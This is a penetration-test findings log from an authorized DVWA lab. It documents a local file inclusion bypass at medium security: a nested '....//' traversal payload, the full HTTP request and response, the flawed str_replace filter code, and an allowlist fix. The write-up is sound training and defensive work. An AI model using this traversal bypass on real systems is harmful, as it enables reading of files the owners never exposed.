# Findings Log — DVWA File Inclusion, Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: File Inclusion
- Security level: medium
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Single-pass traversal filter is bypassable
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/fi/
- Timestamp: 2026-08-18T13:08:26Z
- Description: MEDIUM strips `../` only once. Using `....//....//hackable/flags/fi.php` survived the filter and still resolved to the hidden quote file.
- Evidence:
  - Command: GET `/dvwa/vulnerabilities/fi/?page=....//....//hackable/flags/fi.php&proof=fi-medium-20260818`
  - Output: response included the same hidden quote content as the low-level exploit.
  - Request/Response:

HTTP Request
```http
GET /dvwa/vulnerabilities/fi/?page=....//....//hackable/flags/fi.php&proof=fi-medium-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=sejomihjasqlq5te30oee10l58; security=medium
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
1.) Bond. James Bond
2.) My name is Sherlock Holmes. It is my business to know what other people don't know.
4.) The pool on the roof must have a leak.
<!-- 5.) The world isn't run by weapons anymore, or energy, or money. It's run by little ones and zeroes, little bits of data. It's all just electrons. -->
```
- Why this exchange proves the finding: the traversal payload still reached and rendered the protected file despite the filter.
- Impact: Local file inclusion remains exploitable.
- Remediation: Replace blacklist filtering with an exact allowlist of permitted files.
- Vulnerable code:

```php
$file = str_replace( array( "http://", "https://" ), "", $file );
$file = str_replace( array( "../", "..\\" ), "", $file );
```
- Why it is vulnerable: blacklist replacement is incomplete and bypassable with nested traversal patterns.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\fi\source\medium.php`
